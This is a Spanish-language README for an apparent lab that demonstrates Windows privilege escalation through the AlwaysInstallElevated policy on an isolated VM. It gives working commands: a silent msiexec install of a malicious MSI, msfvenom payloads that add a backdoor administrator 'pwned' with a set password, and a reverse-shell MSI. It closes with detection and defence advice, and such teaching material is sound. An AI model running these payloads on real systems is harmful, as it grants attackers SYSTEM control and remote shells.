# Laboratorio — AlwaysInstallElevated

PoC de escalada por la política **AlwaysInstallElevated** en una VM de Windows **aislada**.
Solo con fines educativos.

## Técnica
Si la política `AlwaysInstallElevated` está a **1 en HKLM y en HKCU**, cualquier usuario puede
instalar paquetes **.MSI con privilegios de SYSTEM**. Un atacante genera un MSI malicioso y lo
instala con `msiexec` → su payload se ejecuta como SYSTEM.

## Uso
1. `setup-vulnerable.ps1`  — (Admin) activa la política en HKLM y en el HKCU de `lowpriv`.
   Crea `lowpriv` / `Lab12345!`.
2. `enumerate.ps1`         — (lowpriv) comprueba que está a **1 en HKLM Y HKCU** (si falta una, NO es explotable).
3. Genera el `evil.msi` (dos opciones, ver abajo) y déjalo junto a `exploit.ps1`.
4. `exploit.ps1`           — (lowpriv) `msiexec /quiet /qn /i evil.msi` → SYSTEM.
   Resultado: `pwned` / `P@ssw0rd123!` en administradores.
5. `cleanup.ps1`           — (Admin) quita la política, borra MSI y usuarios.

## Generar el evil.msi — dos PoC
- **(A) Autocontenida, en la propia víctima (sin Kali):** `make-msi.ps1`
  Crea el `.msi` con PowerShell puro (API COM `WindowsInstaller`) usando una *custom action*
  diferida y **sin impersonación** (`Type 3106` = EXE+Directory+InScript+NoImpersonate) → el
  comando corre como **SYSTEM** al instalar. Es la forma de mantener el lab autocontenido como el
  resto. **>>> Verificar en la VM <<<** (no probado fuera de Windows; si `msiexec` da error de
  validación, usa la opción B).
  ```
  .\make-msi.ps1        # genera evil.msi con el payload por defecto (crea 'pwned' admin)
  .\make-msi.ps1 -Cmd 'net user otro Passw0rd! /add'   # payload a medida
  ```
- **(B) Clásica, en Kali (msfvenom):** la del temario.
  ```
  msfvenom -p windows/x64/exec CMD='net user pwned P@ssw0rd123! /add & net localgroup administradores pwned /add' -f msi -o evil.msi
  # reverse shell:
  msfvenom -p windows/x64/shell_reverse_tcp LHOST=<IP> LPORT=443 -f msi -o evil.msi
  ```

## Por qué hacen falta las DOS ramas
`AlwaysInstallElevated` solo es explotable si vale **1 en HKLM Y en HKCU** a la vez. Con una sola,
Windows instala el MSI con los privilegios del usuario (no SYSTEM). Por eso `enumerate.ps1`
comprueba ambas y `setup` las activa en las dos.

## Detección / defensa
- `reg query HKLM\Software\Policies\Microsoft\Windows\Installer /v AlwaysInstallElevated` (+ HKCU).
- winPEAS / PrivescCheck lo marcan en rojo.
- Nunca habilitar esta política; si aparece, deshabilitarla por GPO.
- `msiexec` también instala desde **UNC/HTTP** (`/i \\srv\evil.msi`): vigilar instalaciones MSI no firmadas.
